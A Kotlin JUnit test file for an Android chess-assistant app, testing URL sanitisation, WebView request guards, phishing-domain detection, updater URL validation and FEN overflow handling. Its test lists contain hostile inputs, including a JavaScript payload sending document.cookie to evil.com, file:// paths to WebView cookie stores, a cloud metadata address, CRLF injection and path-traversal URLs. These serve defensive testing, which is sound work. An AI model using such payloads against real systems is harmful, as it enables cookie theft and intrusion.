package com.duckchess.live.security

import com.duckchess.live.chess.ChessPosition
import com.duckchess.live.engine.MoveQualityClassifier
import com.duckchess.live.model.EngineLine
import com.duckchess.live.model.EvalScore
import com.duckchess.live.model.EvalType
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

class SecurityHardeningTest {

    @Test
    fun `sanitizeUserChessUrl blocks dangerous schemes and parser differentials`() {
        val maliciousInputs = listOf(
            "",
            "   ",
            "javascript:alert(document.cookie)",
            "   JAVASCRIPT:fetch('https://evil.com?'+document.cookie)",
            "data:text/html,<script>alert(1)</script>",
            "vbscript:msgbox(1)",
            "file:///data/data/com.duckchess.live/app_webview/Default/Cookies",
            "file:/sdcard/Download/exploit.html",
            "content://com.duckchess.live.provider/cookies",
            "intent://www.chess.com#Intent;scheme=https;package=com.evil;end",
            "about:blank",
            "blob:https://www.chess.com/550e8400-e29b-41d4-a716-446655440000",
            "market://details?id=com.evil",
            "ws://evil.com/socket",
            "wss://evil.com/socket",
            // WHATWG backslash differential & control characters
            "https://evil.com\\@www.chess.com/login",
            "https://www.chess.com\\evil.com/play",
            "https://www.chess.com/play\r\nX-Injected: 1",
            "https://www.chess.com/play\u0000",
            // Credential / authority phishing (@)
            "https://www.chess.com@evil.com/login",
            "https://user:password@www.chess.com/play/online"
        )

        for (payload in maliciousInputs) {
            assertNull("Expected malicious URL to be rejected: $payload", UrlSecurityValidator.sanitizeUserChessUrl(payload))
        }
    }

    @Test
    fun `sanitizeUserChessUrl blocks localhost private IPs mDNS and engine virtual origin`() {
        val internalTargets = listOf(
            "https://duckchess.local/engine-worker.html",
            "https://anything.local/",
            "https://appassets.androidplatform.net/engine-worker.html",
            "https://engine-0123456789abcdef0123456789abcdef.appassets.androidplatform.net/engine-worker.html",
            "https://localhost/play",
            "https://sub.localhost/play",
            "https://127.0.0.1:8080/",
            "https://10.0.0.1/",
            "https://192.168.1.1/",
            "https://172.16.0.1/",
            "https://169.254.169.254/latest/meta-data/",
            "https://[::1]/",
            "https://[::ffff:127.0.0.1]/",
            "https://2130706433/",
            "https://0x7f.0.0.1/",
            "https://0177.0.0.1/"
        )

        for (target in internalTargets) {
            assertNull("Expected internal/reserved host to be blocked: $target", UrlSecurityValidator.sanitizeUserChessUrl(target))
            assertFalse("Expected WebView request guard to block: $target", UrlSecurityValidator.isAllowedWebViewRequestUrl(target))
        }
    }

    @Test
    fun `sanitizeUserChessUrl upgrades HTTP cleanly strips port 80 and strips tokens from persisted URL`() {
        val upgraded = UrlSecurityValidator.upgradeMainFrameHttpToHttps("http://www.chess.com:80/play/online?session=secret123#frag")
        assertEquals("https://www.chess.com/play/online?session=secret123#frag", upgraded)

        val sanitizedPlay = UrlSecurityValidator.sanitizeUserChessUrl("www.chess.com/play/online?auth_key=abc#token=xyz")
        assertNotNull(sanitizedPlay)
        assertEquals("https://www.chess.com/play/online?auth_key=abc#token=xyz", sanitizedPlay!!.loadableUrl)
        assertEquals("https://www.chess.com/play/online", sanitizedPlay.persistedSafeUrl)

        // Sensitive auth paths must never persist magic-link / login paths to SharedPreferences
        val sanitizedLogin = UrlSecurityValidator.sanitizeUserChessUrl("https://www.chess.com/vi/login?returnUrl=/play")
        assertNotNull(sanitizedLogin)
        assertEquals("https://www.chess.com/", sanitizedLogin!!.persistedSafeUrl)
    }

    @Test
    fun `isSensitiveAuthUrl catches localized nested encoded SPA and OAuth login routes without blocking gameplay`() {
        val sensitiveUrls = listOf(
            "https://www.chess.com/login",
            "https://www.chess.com/vi/login",
            "https://www.chess.com/es/login",
            "https://www.chess.com/login_and_go?returnUrl=https://www.chess.com/play",
            "https://www.chess.com//login",
            "https://www.chess.com/%6Cogin",
            "https://www.chess.com/vi/register",
            "https://www.chess.com/forgot",
            "https://www.chess.com/settings/password",
            "https://www.chess.com/settings/two-factor",
            "https://lichess.org/login",
            "https://lichess.org/signup",
            "https://lichess.org/account/passwd",
            "https://lichess.org/account/twofactor",
            "https://lichess.org/account/security",
            "https://custom-chess.org/#/login",
            "https://custom-chess.org/play?modal=signin",
            "https://accounts.google.com/o/oauth2/v2/auth?client_id=123",
            "https://appleid.apple.com/auth/authorize?client_id=com.chess",
            "https://login.microsoftonline.com/common/oauth2/v2.0/authorize",
            "https://www.facebook.com/v18.0/dialog/oauth",
            "https://discord.com/oauth2/authorize"
        )
        for (u in sensitiveUrls) {
            assertTrue("Expected auth URL to be flagged sensitive: $u", UrlSecurityValidator.isSensitiveAuthUrl(u))
        }

        val gameplayUrls = listOf(
            "https://www.chess.com/play/online",
            "https://www.chess.com/play/computer",
            "https://www.chess.com/game/live/121987654321",
            "https://www.chess.com/vi/play/online",
            "https://lichess.org/",
            "https://lichess.org/AbCdEfGh1234",
            "https://lichess.org/analysis"
        )
        for (u in gameplayUrls) {
            assertFalse("Expected gameplay URL NOT to pause vision capture: $u", UrlSecurityValidator.isSensitiveAuthUrl(u))
        }
    }

    @Test
    fun `classifySiteOrigin prevents phishing domain spoofing of ChessCom and Lichess pills`() {
        assertEquals(
            UrlSecurityValidator.SiteOriginKind.ChessCom,
            UrlSecurityValidator.classifySiteOrigin("https://www.chess.com/play/online")
        )
        assertEquals(
            UrlSecurityValidator.SiteOriginKind.Lichess,
            UrlSecurityValidator.classifySiteOrigin("https://lichess.org/")
        )

        val spoof1 = UrlSecurityValidator.classifySiteOrigin("https://chess.com.evil-login.net/login")
        assertTrue(spoof1 is UrlSecurityValidator.SiteOriginKind.Custom)
        assertEquals("chess.com.evil-login.net", (spoof1 as UrlSecurityValidator.SiteOriginKind.Custom).host)

        val spoof2 = UrlSecurityValidator.classifySiteOrigin("https://evil.net/auth?site=chess.com&next=lichess.org")
        assertTrue(spoof2 is UrlSecurityValidator.SiteOriginKind.Custom)
        assertEquals("evil.net", (spoof2 as UrlSecurityValidator.SiteOriginKind.Custom).host)

        val spoof3 = UrlSecurityValidator.classifySiteOrigin("https://www.chess.com@evil.net/login")
        assertEquals(UrlSecurityValidator.SiteOriginKind.Invalid, spoof3)
    }

    @Test
    fun `mainFrame whitelist blocks unapproved external links and OAuth while suffix label defeats left-prefix phishing`() {
        // Chess.com & Lichess always allowed in main frame
        assertTrue(UrlSecurityValidator.isAllowedInAppMainFrameNavigation("https://www.chess.com/play/online", null))
        assertTrue(UrlSecurityValidator.isAllowedInAppMainFrameNavigation("https://lichess.org/AbCdEf", null))

        // Phishing link clicked inside Chess.com chat must NOT be allowed when no custom host approved
        val chatPhish = "https://accounts.google.com.evil.tld/oauth/signin"
        assertFalse(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(chatPhish, approvedCustomHost = null))
        assertFalse(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(chatPhish, approvedCustomHost = "lichess.org"))

        // Only the exact user-approved custom chess domain (and its subdomains) may navigate in main frame
        assertTrue(
            UrlSecurityValidator.isAllowedInAppMainFrameNavigation(
                "https://play.chesstempo.com/chess-tactics/",
                approvedCustomHost = "chesstempo.com"
            )
        )
        assertFalse(
            UrlSecurityValidator.isAllowedInAppMainFrameNavigation(
                "https://chesstempo.com.evil.tld/",
                approvedCustomHost = "chesstempo.com"
            )
        )

        // Official OAuth providers are permitted in main frame so login never bounces out to external Chess.com APK,
        // while spoofing lookalikes like accounts.google.com.evil.tld are strictly rejected!
        val oauthProviders = listOf(
            "https://accounts.google.com/o/oauth2/v2/auth?client_id=123",
            "https://accounts.google.com.vn/signin/v2/identifier",
            "https://accounts.youtube.com/accounts/SetSID",
            "https://appleid.apple.com/auth/authorize",
            "https://login.microsoftonline.com/common/oauth2/v2.0/authorize",
            "https://www.facebook.com/v18.0/dialog/oauth",
            "https://discord.com/oauth2/authorize"
        )
        for (oauthUrl in oauthProviders) {
            assertTrue(UrlSecurityValidator.isExternalOAuthProviderUrl(oauthUrl))
            assertTrue(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(oauthUrl, approvedCustomHost = null))
            assertTrue(UrlSecurityValidator.isSensitiveAuthUrl(oauthUrl))
        }
        assertFalse(UrlSecurityValidator.isExternalOAuthProviderUrl("https://accounts.google.com.evil.tld/oauth"))
        assertFalse(UrlSecurityValidator.isExternalOAuthProviderUrl("https://accounts.google.evil.com/oauth"))

        // Toolbar domain label MUST preserve the trailing registrable domain (eTLD+1), never left-truncating to "accounts.google.…"
        val realGoogleLabel = UrlSecurityValidator.formatVisibleDomainLabel("accounts.google.com", maxLen = 22)
        val phishGoogleLabel = UrlSecurityValidator.formatVisibleDomainLabel("accounts.google.com.evil.tld", maxLen = 22)
        assertEquals("accounts.google.com", realGoogleLabel)
        assertTrue("Phishing registrable suffix .evil.tld must remain visible: $phishGoogleLabel", phishGoogleLabel.endsWith(".evil.tld"))
        assertFalse(realGoogleLabel == phishGoogleLabel)
    }

    @Test
    fun `Google 2SV SetSID long OAuth URLs and BotGuard blob subresources are allowed while XSS data HTML stays blocked`() {
        val longToken = "A".repeat(4200)
        val setSidUrl = "https://accounts.youtube.com/accounts/SetSID?ssdc=1&sidt=$longToken&continue=https%3A%2F%2Faccounts.google.com%2Fsignin%2Foauth%2Fconsent%3Fstate%3D[abc|def]"
        assertTrue(UrlSecurityValidator.isAllowedWebViewRequestUrl(setSidUrl))
        assertTrue(UrlSecurityValidator.isExternalOAuthProviderUrl(setSidUrl))
        assertTrue(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(setSidUrl, approvedCustomHost = null))
        assertTrue(UrlSecurityValidator.isSensitiveAuthUrl(setSidUrl))

        val gdsUrl = "https://gds.google.com/web/chip?hl=en&continue=https%3A%2F%2Faccounts.google.com%2F"
        assertTrue(UrlSecurityValidator.isExternalOAuthProviderUrl(gdsUrl))
        assertTrue(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(gdsUrl, approvedCustomHost = null))

        // Subresources needed by Google BotGuard & chess web apps
        assertTrue(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("blob:https://accounts.google.com/550e8400-e29b-41d4-a716-446655440000"))
        assertTrue(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("blob:https://www.chess.com/550e8400-e29b-41d4-a716-446655440000"))
        assertTrue(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("data:image/svg+xml;base64,PHN2Zz48L3N2Zz4="))
        assertTrue(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("data:font/woff2;base64,d09GMg=="))

        // Dangerous subresources must stay 403 blocked
        assertFalse(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("data:text/html,<script>alert(1)</script>"))
        assertFalse(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("blob:http://accounts.google.com/123"))
        assertFalse(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("blob:https://localhost/123"))
        assertFalse(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("https://duckchess.local/engine-worker.html"))
    }

    @Test
    fun `validateTrustedGitHubReleaseUrl blocks shared CDN bucket spoofing and dot-segment traversal`() {
        assertEquals(
            "https://github.com/duckconvitt/duckchess-android/releases/download/v2.4/duckchess-live.apk",
            UrlSecurityValidator.validateTrustedGitHubReleaseUrl(
                "https://github.com/duckconvitt/duckchess-android/releases/download/v2.4/duckchess-live.apk",
                requireApkAsset = true
            )
        )
        assertEquals(
            "https://github.com/duckconvitt/duckchess-android/releases/tag/v2.4",
            UrlSecurityValidator.validateTrustedGitHubReleaseUrl(
                "https://github.com/duckconvitt/duckchess-android/releases/tag/v2.4",
                requireApkAsset = false
            )
        )

        val untrustedUpdaterUrls = listOf(
            "https://objects.githubusercontent.com/github-production-release-asset-2e65be/99999/malware.apk",
            "https://github.com/duckconvitt/duckchess-android/../../attacker/evil/releases/download/v9.9/duckchess-live.apk",
            "https://github.com/duckconvitt/duckchess-android/%2e%2e/%2e%2e/attacker/evil/releases/download/v9.9/duckchess-live.apk",
            "https://github.com/duckconvitt.evil.com/duckchess-android/releases/download/v2.4/duckchess-live.apk",
            "https://github.com/duckconvitt/duckchess-android/files/123456/malware.apk",
            "https://github.com/duckconvitt/duckchess-android/releases/download/v2.4/not-an-apk.exe",
            "https://github.com/duckconvitt/duckchess-android/releases/download/v2.4/duckchess-live.apk?redirect=https://evil.com",
            "http://github.com/duckconvitt/duckchess-android/releases/download/v2.4/duckchess-live.apk"
        )
        for (bad in untrustedUpdaterUrls) {
            assertNull(
                "Expected updater URL validator to reject: $bad",
                UrlSecurityValidator.validateTrustedGitHubReleaseUrl(bad, requireApkAsset = true)
            )
            assertNull(
                "Expected tag URL validator to reject: $bad",
                UrlSecurityValidator.validateTrustedGitHubReleaseUrl(bad, requireApkAsset = false)
            )
        }
    }

    @Test
    fun `ChessPosition fromFen and MoveQualityClassifier resist oversized input and 32-bit integer overflow`() {
        val hugeFen = "rnbqkbnr/pppppppp/8/8/8/8/PPPPPPPP/RNBQKBNR w KQkq - 0 1 " + "x".repeat(200)
        assertNull(ChessPosition.fromFen(hugeFen))

        val extremeCountersPos = ChessPosition.fromFen(
            "rnbqkbnr/pppppppp/8/8/4P3/8/PPPP1PPP/RNBQKBNR b KQkq e4 2147483647 2147483647"
        )
        assertNotNull(extremeCountersPos)
        // Invalid en-passant square e4 (rank 4 instead of rank 3/6) must be stripped to -1
        assertEquals(-1, extremeCountersPos!!.epSquare)
        assertTrue(extremeCountersPos.halfmoveClock in 0..1000)
        assertTrue(extremeCountersPos.fullmoveNumber in 1..10_000)

        val e7e5 = extremeCountersPos.parseUciMove("e7e5")
        assertNotNull(e7e5)
        val afterMove = extremeCountersPos.applyMove(e7e5!!)
        assertTrue(afterMove.halfmoveClock >= 0)
        assertTrue(afterMove.fullmoveNumber >= 1)

        // MoveQualityClassifier must never overflow 32-bit Int on extreme CP or MATE scores
        val startPos = ChessPosition.start()
        val lines = listOf(
            EngineLine(
                rank = 1,
                move = "e2e4",
                san = "e4",
                evaluation = EvalScore(EvalType.MATE, Int.MAX_VALUE),
                depth = 20,
                pv = listOf("e2e4", "e7e5")
            ),
            EngineLine(
                rank = 2,
                move = "d2d4",
                san = "d4",
                evaluation = EvalScore(EvalType.CP, Int.MIN_VALUE),
                depth = 20,
                pv = listOf("d2d4", "d7d5")
            )
        )
        val suggestions = MoveQualityClassifier.buildMoveSuggestions(startPos, lines)
        // Before overflow clamping, bestScore - Int.MIN_VALUE overflowed negative -> loss = 0 -> falsely kept d2d4.
        // With overflow clamping, loss > 100cp properly rejects the losing d2d4 blunder and keeps only e2e4.
        assertEquals(1, suggestions.size)
        assertEquals("e2e4", suggestions[0].move)
    }
}
